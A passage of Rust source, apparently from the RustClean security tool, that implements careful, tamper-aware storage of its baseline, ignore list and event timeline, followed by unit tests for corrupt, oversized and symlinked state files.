//! RustClean's own security state, in `<data dir>/security/`:
//! `baseline.json`, `allowlist.json` (ignored signals) and `timeline.jsonl`.
//!
//! These files are untrusted input. Any program running as this user can
//! edit them, so nothing here is tamper-proof. They are read with a size cap
//! and never through a link, and a file that cannot be understood is left
//! exactly where it is until the user asks for a new one; the old one is then
//! renamed, not deleted. Writes replace a whole file by renaming a finished
//! temporary file over it.
//!
//! No command arguments, file contents or environment values are stored.

use std::collections::{BTreeMap, BTreeSet, HashSet};
use std::fs;
use std::io::{ErrorKind, Read, Write};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use rustclean_safety::platform;
use serde::{Deserialize, Serialize};

use crate::baseline::{Baseline, Hash, Marks};
use crate::local_scan::{is_link_like, open_no_follow};
use crate::model::{Detection, Subject};

pub const SCHEMA_VERSION: u32 = 1;
pub const TIMELINE_MAX_ENTRIES: usize = 1000;
pub const TIMELINE_MAX_AGE_SECS: u64 = 30 * 86_400;

const MAX_BASELINE_BYTES: u64 = 4 * 1024 * 1024;
const MAX_ALLOWLIST_BYTES: u64 = 4 * 1024 * 1024;
const MAX_TIMELINE_BYTES: u64 = 8 * 1024 * 1024;
/// Later than this is not a real time (about the year 5000).
const MAX_TIME: u64 = 100_000_000_000;
const MAX_PATH_TEXT: usize = 32 * 1024;
const MAX_RULE_TEXT: usize = 32;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum StateFile {
    Baseline,
    Allowlist,
    Timeline,
}

impl StateFile {
    pub const ALL: [StateFile; 3] = [Self::Baseline, Self::Allowlist, Self::Timeline];

    pub fn file_name(self) -> &'static str {
        match self {
            Self::Baseline => "baseline.json",
            Self::Allowlist => "allowlist.json",
            Self::Timeline => "timeline.jsonl",
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Self::Baseline => "Baseline",
            Self::Allowlist => "Ignore list",
            Self::Timeline => "Timeline",
        }
    }

    fn max_bytes(self) -> u64 {
        match self {
            Self::Baseline => MAX_BASELINE_BYTES,
            Self::Allowlist => MAX_ALLOWLIST_BYTES,
            Self::Timeline => MAX_TIMELINE_BYTES,
        }
    }
}

/// Why a state file is not being used.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Damage {
    /// Not the expected format, or cut short.
    Corrupt,
    /// Written by a newer RustClean.
    Newer(u64),
    TooLarge,
    /// A link, a folder or a special file; it is not followed or read.
    NotAFile,
    Unreadable(String),
}

impl Damage {
    pub fn describe(&self) -> String {
        match self {
            Self::Corrupt => "it is damaged or not in the expected format".into(),
            Self::Newer(v) => format!("it was written by a newer RustClean (format {v})"),
            Self::TooLarge => "it is larger than RustClean will read".into(),
            Self::NotAFile => "it is a link or not a regular file".into(),
            Self::Unreadable(e) => format!("it could not be read ({e})"),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Loaded<T> {
    Missing,
    Ready(T),
    Damaged(Damage),
}

impl<T> Loaded<T> {
    pub fn ready(&self) -> Option<&T> {
        match self {
            Self::Ready(value) => Some(value),
            _ => None,
        }
    }

    pub fn damage(&self) -> Option<&Damage> {
        match self {
            Self::Damaged(damage) => Some(damage),
            _ => None,
        }
    }
}

/// A path as stored text. Paths that are not valid Unicode are hex encoded
/// behind a NUL, which no real path contains, so two never collide.
pub fn path_key(path: &Path) -> String {
    match path.to_str() {
        Some(text) => text.to_string(),
        None => {
            let hex: String = path
                .as_os_str()
                .as_encoded_bytes()
                .iter()
                .map(|b| format!("{b:02x}"))
                .collect();
            format!("\0{hex}")
        }
    }
}

fn to_hex(hash: &Hash) -> String {
    blake3::Hash::from(*hash).to_hex().to_string()
}

fn from_hex(text: &str) -> Option<Hash> {
    blake3::Hash::from_hex(text).ok().map(|h| *h.as_bytes())
}

/// `Err` if present but not a hash.
fn optional_hash(text: Option<&str>) -> Result<Option<Hash>, Damage> {
    text.map(|t| from_hex(t).ok_or(Damage::Corrupt)).transpose()
}

// ---- ignore list ---------------------------------------------------------

/// What "Ignore" applies to: one rule, on one path, with exactly these
/// contents. Any change to the contents revives the signal.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct IgnoreKey {
    pub rule: String,
    /// [`path_key`] of the startup definition or file.
    pub path: String,
    pub hash: [u8; 32],
}

impl IgnoreKey {
    /// `None` when the detection cannot be ignored: its contents could not be
    /// fingerprinted, or it is about a running process.
    pub fn of(detection: &Detection) -> Option<Self> {
        let path = match &detection.subject {
            Subject::StartupItem(path) | Subject::File(path) => path,
            Subject::Process { .. } => return None,
        };
        Some(Self {
            rule: detection.rule.id.to_string(),
            path: path_key(path),
            hash: detection.content_hash?,
        })
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Ignored {
    pub key: IgnoreKey,
    pub added: u64,
}

/// The signals the user chose to ignore. It only affects what is counted:
/// never what is detected, and never what may be quarantined or removed.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Allowlist {
    entries: BTreeMap<IgnoreKey, u64>,
}

impl Allowlist {
    pub fn contains(&self, detection: &Detection) -> bool {
        IgnoreKey::of(detection).is_some_and(|k| self.entries.contains_key(&k))
    }

    /// Replaces an older entry for the same rule and path.
    pub fn add(&mut self, key: IgnoreKey, now: u64) {
        self.entries
            .retain(|k, _| k.rule != key.rule || k.path != key.path);
        self.entries.insert(key, now);
    }

    pub fn remove(&mut self, key: &IgnoreKey) {
        self.entries.remove(key);
    }

    pub fn len(&self) -> usize {
        self.entries.len()
    }

    pub fn is_empty(&self) -> bool {
        self.entries.is_empty()
    }

    /// Newest first.
    pub fn entries(&self) -> Vec<Ignored> {
        let mut entries: Vec<Ignored> = self
            .entries
            .iter()
            .map(|(key, added)| Ignored {
                key: key.clone(),
                added: *added,
            })
            .collect();
        entries.sort_by(|a, b| b.added.cmp(&a.added).then(a.key.cmp(&b.key)));
        entries
    }
}

// ---- timeline ------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EventKind {
    NewDetection,
    Ignored,
    Unignored,
    BaselineReset,
    /// One startup item was marked as reviewed.
    Reviewed,
    Quarantined,
}

impl EventKind {
    pub fn label(self) -> &'static str {
        match self {
            Self::NewDetection => "New signal",
            Self::Ignored => "Ignored",
            Self::Unignored => "Stopped ignoring",
            Self::BaselineReset => "Baseline reset",
            Self::Reviewed => "Marked as reviewed",
            Self::Quarantined => "Moved to Quarantine",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Event {
    pub time: u64,
    pub kind: EventKind,
    pub rule: Option<String>,
    /// [`path_key`] of the subject.
    pub path: Option<String>,
    pub hash: Option<[u8; 32]>,
}

impl Event {
    pub fn new(kind: EventKind, time: u64) -> Self {
        Self {
            time,
            kind,
            rule: None,
            path: None,
            hash: None,
        }
    }

    /// An event about a detection: its rule, path and hash, and nothing of
    /// its evidence. `None` for a process whose file is unknown.
    pub fn about(kind: EventKind, time: u64, detection: &Detection) -> Option<Self> {
        let path = match &detection.subject {
            Subject::StartupItem(path) | Subject::File(path) => path,
            Subject::Process { exe, .. } => exe.as_ref()?,
        };
        Some(Self {
            time,
            kind,
            rule: Some(detection.rule.id.to_string()),
            path: Some(path_key(path)),
            hash: detection.content_hash,
        })
    }

    /// What makes two "new signal" events the same signal.
    fn identity(&self) -> (Option<String>, Option<String>, Option<Hash>) {
        (self.rule.clone(), self.path.clone(), self.hash)
    }
}

/// Oldest first.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Timeline {
    pub events: Vec<Event>,
    /// Lines that could not be read and were skipped.
    pub malformed: usize,
}

#[derive(Serialize, Deserialize)]
struct EventRow {
    v: u64,
    time: u64,
    event: EventKind,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    rule: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    hash: Option<String>,
}

fn event_line(event: &Event) -> Result<Vec<u8>, String> {
    let mut line = serde_json::to_vec(&EventRow {
        v: u64::from(SCHEMA_VERSION),
        time: event.time,
        event: event.kind,
        rule: event.rule.clone(),
        path: event.path.clone(),
        hash: event.hash.as_ref().map(to_hex),
    })
    .map_err(|e| e.to_string())?;
    line.push(b'\n');
    Ok(line)
}

fn parse_event(line: &[u8]) -> Option<Event> {
    let row: EventRow = serde_json::from_slice(line).ok()?;
    if row.v != u64::from(SCHEMA_VERSION)
        || row.time > MAX_TIME
        || row.rule.as_ref().is_some_and(|r| r.len() > MAX_RULE_TEXT)
        || row.path.as_ref().is_some_and(|p| p.len() > MAX_PATH_TEXT)
    {
        return None;
    }
    Some(Event {
        time: row.time,
        kind: row.event,
        rule: row.rule,
        path: row.path,
        hash: optional_hash(row.hash.as_deref()).ok()?,
    })
}

fn parse_timeline(bytes: &[u8]) -> Result<Timeline, Damage> {
    let mut timeline = Timeline::default();
    for line in bytes.split(|b| *b == b'\n') {
        if line.iter().all(u8::is_ascii_whitespace) {
            continue;
        }
        // A newer version must not be rewritten, which would drop its lines.
        if let Some(v) = version_of(line).filter(|v| *v > u64::from(SCHEMA_VERSION)) {
            return Err(Damage::Newer(v));
        }
        match parse_event(line) {
            Some(event) => timeline.events.push(event),
            None => timeline.malformed += 1,
        }
    }
    Ok(timeline)
}

/// Drops expired events, then the oldest beyond the cap.
fn trim(events: &mut Vec<Event>, now: u64) {
    events.retain(|e| e.time.saturating_add(TIMELINE_MAX_AGE_SECS) >= now);
    let excess = events.len().saturating_sub(TIMELINE_MAX_ENTRIES);
    events.drain(..excess);
}

// ---- JSON documents ------------------------------------------------------

fn version_of(bytes: &[u8]) -> Option<u64> {
    #[derive(Deserialize)]
    struct Versioned {
        #[serde(alias = "v")]
        version: u64,
    }
    serde_json::from_slice::<Versioned>(bytes)
        .ok()
        .map(|v| v.version)
}

fn parse_document<T: for<'de> Deserialize<'de>>(bytes: &[u8]) -> Result<T, Damage> {
    match version_of(bytes) {
        Some(v) if v > u64::from(SCHEMA_VERSION) => Err(Damage::Newer(v)),
        Some(v) if v == u64::from(SCHEMA_VERSION) => {
            serde_json::from_slice(bytes).map_err(|_| Damage::Corrupt)
        }
        _ => Err(Damage::Corrupt),
    }
}

#[derive(Serialize, Deserialize)]
struct BaselineDocument {
    version: u32,
    created: u64,
    updated: u64,
    items: Vec<BaselineRow>,
    unread: BTreeSet<String>,
}

#[derive(Serialize, Deserialize)]
struct BaselineRow {
    path: String,
    definition: Option<String>,
    program: Option<String>,
}

fn parse_baseline(bytes: &[u8]) -> Result<Baseline, Damage> {
    let doc: BaselineDocument = parse_document(bytes)?;
    if doc.created > MAX_TIME || doc.updated > MAX_TIME {
        return Err(Damage::Corrupt);
    }
    let items = doc
        .items
        .into_iter()
        .map(|row| {
            let marks = Marks {
                definition: optional_hash(row.definition.as_deref())?,
                program: optional_hash(row.program.as_deref())?,
            };
            Ok((row.path, marks))
        })
        .collect::<Result<_, Damage>>()?;
    Ok(Baseline {
        created: doc.created,
        updated: doc.updated,
        items,
        unread: doc.unread,
    })
}

#[derive(Serialize, Deserialize)]
struct AllowlistDocument {
    version: u32,
    entries: Vec<AllowlistRow>,
}

#[derive(Serialize, Deserialize)]
struct AllowlistRow {
    rule: String,
    path: String,
    hash: String,
    added: u64,
}

fn parse_allowlist(bytes: &[u8]) -> Result<Allowlist, Damage> {
    let doc: AllowlistDocument = parse_document(bytes)?;
    let entries = doc
        .entries
        .into_iter()
        .map(|row| {
            if row.added > MAX_TIME
                || row.rule.len() > MAX_RULE_TEXT
                || row.path.len() > MAX_PATH_TEXT
            {
                return Err(Damage::Corrupt);
            }
            let key = IgnoreKey {
                hash: from_hex(&row.hash).ok_or(Damage::Corrupt)?,
                rule: row.rule,
                path: row.path,
            };
            Ok((key, row.added))
        })
        .collect::<Result<_, Damage>>()?;
    Ok(Allowlist { entries })
}

// ---- files ---------------------------------------------------------------

/// The state files of one data directory.
#[derive(Debug, Clone)]
pub struct Store {
    dir: PathBuf,
}

fn io_damage(e: std::io::Error) -> Damage {
    Damage::Unreadable(e.kind().to_string())
}

/// A name next to the target that no other writer is using.
fn temporary_name(file_name: &str) -> String {
    static NEXT: AtomicU64 = AtomicU64::new(0);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_nanos());
    format!(
        ".{file_name}.tmp-{}-{}-{nanos}",
        std::process::id(),
        NEXT.fetch_add(1, Ordering::Relaxed)
    )
}

impl Store {
    /// `data_dir` is `safety::app_data_dir(home)` outside tests. Nothing is
    /// created until something is written.
    pub fn new(data_dir: &Path) -> Self {
        Self {
            dir: data_dir.join("security"),
        }
    }

    pub fn dir(&self) -> &Path {
        &self.dir
    }

    fn path(&self, file: StateFile) -> PathBuf {
        self.dir.join(file.file_name())
    }

    /// `Ok(None)` if the folder does not exist yet.
    fn check_dir(&self) -> Result<Option<()>, Damage> {
        match fs::symlink_metadata(&self.dir) {
            Ok(m) if is_link_like(&m) || !m.is_dir() => Err(Damage::NotAFile),
            Ok(_) => Ok(Some(())),
            Err(e) if e.kind() == ErrorKind::NotFound => Ok(None),
            Err(e) => Err(io_damage(e)),
        }
    }

    /// The raw bytes, or `None` if there is no file. Reading creates nothing.
    fn read(&self, file: StateFile) -> Result<Option<Vec<u8>>, Damage> {
        if self.check_dir()?.is_none() {
            return Ok(None);
        }
        let path = self.path(file);
        let max = file.max_bytes();
        let check = |m: &fs::Metadata| {
            if is_link_like(m) || !m.is_file() {
                Err(Damage::NotAFile)
            } else if m.len() > max {
                Err(Damage::TooLarge)
            } else {
                Ok(())
            }
        };
        match fs::symlink_metadata(&path) {
            Ok(m) => check(&m)?,
            Err(e) if e.kind() == ErrorKind::NotFound => return Ok(None),
            Err(e) => return Err(io_damage(e)),
        }
        let handle = open_no_follow(&path).map_err(io_damage)?;
        check(&handle.metadata().map_err(io_damage)?)?;
        let mut bytes = Vec::new();
        handle
            .take(max + 1)
            .read_to_end(&mut bytes)
            .map_err(io_damage)?;
        if bytes.len() as u64 > max {
            return Err(Damage::TooLarge);
        }
        Ok(Some(bytes))
    }

    fn load<T>(
        &self,
        file: StateFile,
        parse: impl FnOnce(&[u8]) -> Result<T, Damage>,
    ) -> Loaded<T> {
        match self.read(file) {
            Ok(None) => Loaded::Missing,
            Ok(Some(bytes)) => match parse(&bytes) {
                Ok(value) => Loaded::Ready(value),
                Err(damage) => Loaded::Damaged(damage),
            },
            Err(damage) => Loaded::Damaged(damage),
        }
    }

    pub fn load_baseline(&self) -> Loaded<Baseline> {
        self.load(StateFile::Baseline, parse_baseline)
    }

    pub fn load_allowlist(&self) -> Loaded<Allowlist> {
        self.load(StateFile::Allowlist, parse_allowlist)
    }

    /// Expired and excess events are left out.
    pub fn load_timeline(&self, now: u64) -> Loaded<Timeline> {
        self.load(StateFile::Timeline, |bytes| {
            let mut timeline = parse_timeline(bytes)?;
            trim(&mut timeline.events, now);
            Ok(timeline)
        })
    }

    /// Fails rather than replace a file that could not be understood.
    fn refuse_damaged<T>(file: StateFile, loaded: Loaded<T>) -> Result<(), String> {
        match loaded.damage() {
            Some(damage) => Err(format!(
                "{} was not changed because {}.",
                file.label(),
                damage.describe()
            )),
            None => Ok(()),
        }
    }

    fn write(&self, file: StateFile, bytes: &[u8]) -> Result<(), String> {
        let failed = |e: &dyn std::fmt::Display| {
            format!("Could not save the {}: {e}", file.label().to_lowercase())
        };
        if bytes.len() as u64 > file.max_bytes() {
            return Err(failed(&"it would be too large"));
        }
        platform::create_private_dir(&self.dir).map_err(|e| failed(&e))?;
        self.check_dir().map_err(|d| failed(&d.describe()))?;
        let temporary = self.dir.join(temporary_name(file.file_name()));
        let mut handle = platform::create_private_new(&temporary).map_err(|e| failed(&e))?;
        let written = handle.write_all(bytes).and_then(|()| handle.sync_all());
        drop(handle);
        // `rename` replaces an existing file on Windows too.
        written
            .and_then(|()| fs::rename(&temporary, self.path(file)))
            .map_err(|e| {
                // Our own unfinished file; the old state is untouched.
                if let Err(cleanup) = fs::remove_file(&temporary) {
                    tracing::warn!("could not remove a temporary state file: {cleanup}");
                }
                failed(&e)
            })
    }

    fn write_json(&self, file: StateFile, document: &impl Serialize) -> Result<(), String> {
        let bytes = serde_json::to_vec(document).map_err(|e| e.to_string())?;
        self.write(file, &bytes)
    }

    pub fn save_baseline(&self, baseline: &Baseline) -> Result<(), String> {
        Self::refuse_damaged(StateFile::Baseline, self.load_baseline())?;
        self.write_json(
            StateFile::Baseline,
            &BaselineDocument {
                version: SCHEMA_VERSION,
                created: baseline.created,
                updated: baseline.updated,
                items: baseline
                    .items
                    .iter()
                    .map(|(path, marks)| BaselineRow {
                        path: path.clone(),
                        definition: marks.definition.as_ref().map(to_hex),
                        program: marks.program.as_ref().map(to_hex),
                    })
                    .collect(),
                unread: baseline.unread.clone(),
            },
        )
    }

    pub fn save_allowlist(&self, allowlist: &Allowlist) -> Result<(), String> {
        Self::refuse_damaged(StateFile::Allowlist, self.load_allowlist())?;
        self.write_json(
            StateFile::Allowlist,
            &AllowlistDocument {
                version: SCHEMA_VERSION,
                entries: allowlist
                    .entries
                    .iter()
                    .map(|(key, added)| AllowlistRow {
                        rule: key.rule.clone(),
                        path: key.path.clone(),
                        hash: to_hex(&key.hash),
                        added: *added,
                    })
                    .collect(),
            },
        )
    }

    /// Appends events. A "new signal" already in the timeline is not added
    /// again. If damaged lines would be lost by rewriting, a copy of the old
    /// file is kept first.
    pub fn record(&self, events: &[Event], now: u64) -> Result<(), String> {
        let refuse = |damage: Damage| {
            Self::refuse_damaged::<()>(StateFile::Timeline, Loaded::Damaged(damage))
        };
        let original = match self.read(StateFile::Timeline) {
            Ok(bytes) => bytes.unwrap_or_default(),
            Err(damage) => return refuse(damage),
        };
        let mut timeline = match parse_timeline(&original) {
            Ok(timeline) => timeline,
            Err(damage) => return refuse(damage),
        };
        let before = timeline.events.len();
        trim(&mut timeline.events, now);
        let expired = before != timeline.events.len();
        let mut seen: HashSet<_> = timeline
            .events
            .iter()
            .filter(|e| e.kind == EventKind::NewDetection)
            .map(Event::identity)
            .collect();
        let mut added = false;
        for event in events {
            if event.kind != EventKind::NewDetection || seen.insert(event.identity()) {
                timeline.events.push(event.clone());
                added = true;
            }
        }
        if !added && !expired {
            return Ok(());
        }
        trim(&mut timeline.events, now);
        let mut lines = timeline
            .events
            .iter()
            .map(event_line)
            .collect::<Result<Vec<_>, _>>()?;
        // Stay under the size we are willing to read back.
        let mut size: u64 = lines.iter().map(|l| l.len() as u64).sum();
        let mut oldest = 0;
        while size > MAX_TIMELINE_BYTES {
            size -= lines[oldest].len() as u64;
            oldest += 1;
        }
        lines.drain(..oldest);
        if timeline.malformed > 0 {
            self.keep_copy(StateFile::Timeline, &original, now)?;
        }
        self.write(StateFile::Timeline, &lines.concat())
    }

    /// Empties the timeline. The caller confirms with the user first.
    pub fn clear_timeline(&self) -> Result<(), String> {
        Self::refuse_damaged(StateFile::Timeline, self.load_timeline(0))?;
        self.write(StateFile::Timeline, b"")
    }

    /// An unused `<name>.corrupt-<time>` path.
    fn corrupt_name(&self, file: StateFile, now: u64) -> Result<PathBuf, String> {
        let base = format!("{}.corrupt-{now}", file.file_name());
        (0..1000)
            .map(|n| match n {
                0 => self.dir.join(&base),
                n => self.dir.join(format!("{base}-{n}")),
            })
            .find(|p| matches!(fs::symlink_metadata(p), Err(e) if e.kind() == ErrorKind::NotFound))
            .ok_or_else(|| "Too many saved copies already exist.".to_string())
    }

    fn keep_copy(&self, file: StateFile, bytes: &[u8], now: u64) -> Result<(), String> {
        let to = self.corrupt_name(file, now)?;
        platform::create_private_new(&to)
            .and_then(|mut f| f.write_all(bytes))
            .map_err(|e| format!("Could not keep a copy of the damaged file: {e}"))
    }

    /// Renames a damaged file to `<name>.corrupt-<time>` so that a new one can
    /// be started. Only call this after the user asked for it. Returns where
    /// the old file went.
    pub fn set_aside(&self, file: StateFile, now: u64) -> Result<PathBuf, String> {
        if self.check_dir().is_err() {
            return Err(
                "RustClean's security folder is a link or not a folder, so nothing was changed."
                    .into(),
            );
        }
        let to = self.corrupt_name(file, now)?;
        // Renaming a link moves the link itself, never what it points to.
        fs::rename(self.path(file), &to)
            .map_err(|e| format!("Could not set the damaged file aside: {e}"))?;
        Ok(to)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::baseline::StartupState;
    use crate::rules::persistence::{HIDDEN_NAME, INLINE_SCRIPT};
    use crate::rules::process::HIDDEN_EXECUTABLE;

    const NOW: u64 = 1_800_000_000;

    fn store() -> (tempfile::TempDir, Store) {
        let tmp = tempfile::tempdir().unwrap();
        let dir = platform::canonicalize(tmp.path()).unwrap();
        let store = Store::new(&dir.join("data"));
        (tmp, store)
    }

    fn put(store: &Store, file: StateFile, bytes: &[u8]) {
        fs::create_dir_all(store.dir()).unwrap();
        fs::write(store.path(file), bytes).unwrap();
    }

    fn names(store: &Store) -> Vec<String> {
        let mut names: Vec<String> = fs::read_dir(store.dir())
            .unwrap()
            .map(|e| e.unwrap().file_name().into_string().unwrap())
            .collect();
        names.sort();
        names
    }

    fn detection(subject: Subject, hash: Option<u8>) -> Detection {
        Detection {
            rule: &HIDDEN_NAME,
            subject,
            evidence: Vec::new(),
            content_hash: hash.map(|b| [b; 32]),
        }
    }

    fn startup(name: &str, hash: Option<u8>) -> Detection {
        detection(
            Subject::StartupItem(PathBuf::from("/fixture").join(name)),
            hash,
        )
    }

    fn baseline() -> Baseline {
        Baseline::record(
            &[StartupState {
                definition: "/fixture/a.plist".into(),
                program: Some("/fixture/tool".into()),
                definition_hash: Some([1; 32]),
                program_hash: None,
            }],
            &[PathBuf::from("/fixture/locked")],
            NOW,
        )
    }

    fn allowlist() -> Allowlist {
        let mut list = Allowlist::default();
        list.add(IgnoreKey::of(&startup("a.plist", Some(1))).unwrap(), NOW);
        list
    }

    fn event(kind: EventKind, time: u64, name: &str) -> Event {
        Event::about(kind, time, &startup(name, Some(1))).unwrap()
    }

    #[test]
    fn missing_files_load_as_missing_and_reading_creates_nothing() {
        let (_tmp, store) = store();
        assert_eq!(store.load_baseline(), Loaded::Missing);
        assert_eq!(store.load_allowlist(), Loaded::Missing);
        assert_eq!(store.load_timeline(NOW), Loaded::Missing);
        assert!(!store.dir().exists());
    }

    #[test]
    fn saved_state_reads_back_and_overwrites_atomically() {
        let (_tmp, store) = store();
        store.save_baseline(&baseline()).unwrap();
        store.save_allowlist(&allowlist()).unwrap();
        assert_eq!(store.load_baseline(), Loaded::Ready(baseline()));
        assert_eq!(store.load_allowlist(), Loaded::Ready(allowlist()));

        // Replacing an existing file works and leaves no temporary file.
        let mut next = baseline();
        next.updated += 5;
        store.save_baseline(&next).unwrap();
        assert_eq!(store.load_baseline(), Loaded::Ready(next));
        assert_eq!(names(&store), ["allowlist.json", "baseline.json"]);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = |p: &Path| fs::metadata(p).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode(store.dir()), 0o700);
            assert_eq!(mode(&store.path(StateFile::Baseline)), 0o600);
        }
    }

    fn assert_damaged_and_kept(store: &Store, expected: &Damage, bytes: &[u8]) {
        for file in StateFile::ALL {
            put(store, file, bytes);
        }
        assert_eq!(store.load_baseline().damage(), Some(expected));
        assert_eq!(store.load_allowlist().damage(), Some(expected));
        // Nothing is silently written over.
        assert!(store.save_baseline(&baseline()).is_err());
        assert!(store.save_allowlist(&allowlist()).is_err());
        for file in [StateFile::Baseline, StateFile::Allowlist] {
            assert_eq!(fs::read(store.path(file)).unwrap(), bytes);
        }
    }

    #[test]
    fn corrupt_and_truncated_files_are_not_overwritten() {
        let (_tmp, full) = store();
        full.save_baseline(&baseline()).unwrap();
        let whole = fs::read(full.path(StateFile::Baseline)).unwrap();
        for bytes in [
            &b""[..],
            b"not json",
            b"{}",
            b"{\"version\":0}",
            b"{\"version\":1}",
            b"\xff\xfe\x00",
            &whole[..whole.len() / 2],
        ] {
            let (_tmp, store) = store();
            assert_damaged_and_kept(&store, &Damage::Corrupt, bytes);
        }
        // A bad hash spoils the whole file: nothing is half-trusted.
        let (_tmp, store) = store();
        put(
            &store,
            StateFile::Allowlist,
            br#"{"version":1,"entries":[{"rule":"PER-003","path":"/a","hash":"zz","added":1}]}"#,
        );
        assert_eq!(store.load_allowlist().damage(), Some(&Damage::Corrupt));
    }

    #[test]
    fn newer_versions_are_left_alone() {
        let (_tmp, store) = store();
        assert_damaged_and_kept(&store, &Damage::Newer(2), b"{\"version\":2,\"new\":true}");
        let line = b"{\"v\":2,\"time\":1,\"event\":\"something_new\"}\n";
        put(&store, StateFile::Timeline, line);
        assert_eq!(store.load_timeline(NOW).damage(), Some(&Damage::Newer(2)));
        assert!(
            store
                .record(&[event(EventKind::Ignored, NOW, "a")], NOW)
                .is_err()
        );
        assert!(store.clear_timeline().is_err());
        assert_eq!(fs::read(store.path(StateFile::Timeline)).unwrap(), line);
    }

    #[test]
    fn oversized_files_are_refused() {
        let (_tmp, store) = store();
        fs::create_dir_all(store.dir()).unwrap();
        for file in StateFile::ALL {
            fs::File::create(store.path(file))
                .unwrap()
                .set_len(file.max_bytes() + 1)
                .unwrap();
        }
        assert_eq!(store.load_baseline().damage(), Some(&Damage::TooLarge));
        assert_eq!(store.load_allowlist().damage(), Some(&Damage::TooLarge));
        assert_eq!(store.load_timeline(NOW).damage(), Some(&Damage::TooLarge));
        assert!(store.save_baseline(&baseline()).is_err());
        assert!(
            store
                .record(&[event(EventKind::Ignored, NOW, "a")], NOW)
                .is_err()
        );
    }

    #[test]
    fn folders_in_place_of_files_are_refused() {
        let (_tmp, store) = store();
        for file in StateFile::ALL {
            fs::create_dir_all(store.path(file)).unwrap();
        }
        assert_eq!(store.load_baseline().damage(), Some(&Damage::NotAFile));
        assert!(store.save_allowlist(&allowlist()).is_err());
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_files_are_never_followed() {
        let (_tmp, store) = store();
        fs::create_dir_all(store.dir()).unwrap();
        // A perfectly valid file elsewhere must still not be read or written.
        let (_other_tmp, other) = self::store();
        other.save_baseline(&baseline()).unwrap();
        other.save_allowlist(&allowlist()).unwrap();
        other
            .record(&[event(EventKind::Ignored, NOW, "a")], NOW)
            .unwrap();
        let before: Vec<_> = StateFile::ALL
            .iter()
            .map(|f| fs::read(other.path(*f)).unwrap())
            .collect();
        for file in StateFile::ALL {
            std::os::unix::fs::symlink(other.path(file), store.path(file)).unwrap();
        }
        assert_eq!(store.load_baseline().damage(), Some(&Damage::NotAFile));
        assert_eq!(store.load_allowlist().damage(), Some(&Damage::NotAFile));
        assert_eq!(store.load_timeline(NOW).damage(), Some(&Damage::NotAFile));
        assert!(store.save_baseline(&Baseline::default()).is_err());
        assert!(store.save_allowlist(&Allowlist::default()).is_err());
        assert!(
            store
                .record(&[event(EventKind::Unignored, NOW, "a")], NOW)
                .is_err()
        );
        assert!(store.clear_timeline().is_err());
        // Setting aside moves the link, not its target.
        let moved = store.set_aside(StateFile::Baseline, NOW).unwrap();
        assert!(
            fs::symlink_metadata(moved)
                .unwrap()
                .file_type()
                .is_symlink()
        );
        for (file, bytes) in StateFile::ALL.iter().zip(before) {
            assert_eq!(fs::read(other.path(*file)).unwrap(), bytes);
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_symlinked_security_folder_is_refused() {
        let (tmp, store) = store();
        let elsewhere = tmp.path().join("elsewhere");
        fs::create_dir_all(&elsewhere).unwrap();
        fs::create_dir_all(store.dir().parent().unwrap()).unwrap();
        std::os::unix::fs::symlink(&elsewhere, store.dir()).unwrap();
        assert_eq!(store.load_baseline().damage(), Some(&Damage::NotAFile));
        assert!(store.save_baseline(&baseline()).is_err());
        assert!(store.set_aside(StateFile::Baseline, NOW).is_err());
        assert_eq!(fs::read_dir(elsewhere).unwrap().count(), 0);
    }

    #[test]
    fn setting_aside_keeps_every_copy() {
        let (_tmp, store) = store();
        for text in ["first", "second"] {
            put(&store, StateFile::Allowlist, text.as_bytes());
            store.set_aside(StateFile::Allowlist, NOW).unwrap();
        }
        assert_eq!(store.load_allowlist(), Loaded::Missing);
        let kept = names(&store);
        assert_eq!(
            kept,
            [
                format!("allowlist.json.corrupt-{NOW}"),
                format!("allowlist.json.corrupt-{NOW}-1"),
            ]
        );
        assert_eq!(fs::read(store.dir().join(&kept[0])).unwrap(), b"first");
        store.save_allowlist(&allowlist()).unwrap();
    }

    #[test]
    fn concurrent_writers_never_leave_a_partial_file() {
        let (_tmp, store) = store();
        store.save_allowlist(&allowlist()).unwrap();
        std::thread::scope(|scope| {
            for _ in 0..4 {
                scope.spawn(|| {
                    for _ in 0..10 {
                        // A rename can be refused on Windows while another
                        // handle is open; the file must stay whole.
                        let _ = store.save_allowlist(&allowlist());
                        assert!(
                            store
                                .record(&[event(EventKind::Ignored, NOW, "a")], NOW)
                                .is_ok()
                                || cfg!(windows)
                        );
                        if !cfg!(windows) {
                            assert_eq!(store.load_allowlist(), Loaded::Ready(allowlist()));
                        }
                    }
                });
            }
        });
        assert_eq!(store.load_allowlist(), Loaded::Ready(allowlist()));
        assert_eq!(store.load_timeline(NOW).ready().unwrap().malformed, 0);
    }

    #[test]
    fn ignoring_expires_when_the_contents_change() {
        let list = allowlist();
        assert!(list.contains(&startup("a.plist", Some(1))));
        assert!(!list.contains(&startup("a.plist", Some(2))), "changed");
        assert!(!list.contains(&startup("b.plist", Some(1))), "other path");
        let mut other_rule = startup("a.plist", Some(1));
        other_rule.rule = &INLINE_SCRIPT;
        assert!(!list.contains(&other_rule));
    }

    #[test]
    fn a_changed_definition_or_program_revives_an_ignored_item() {
        let state = |definition: u8, program: u8| StartupState {
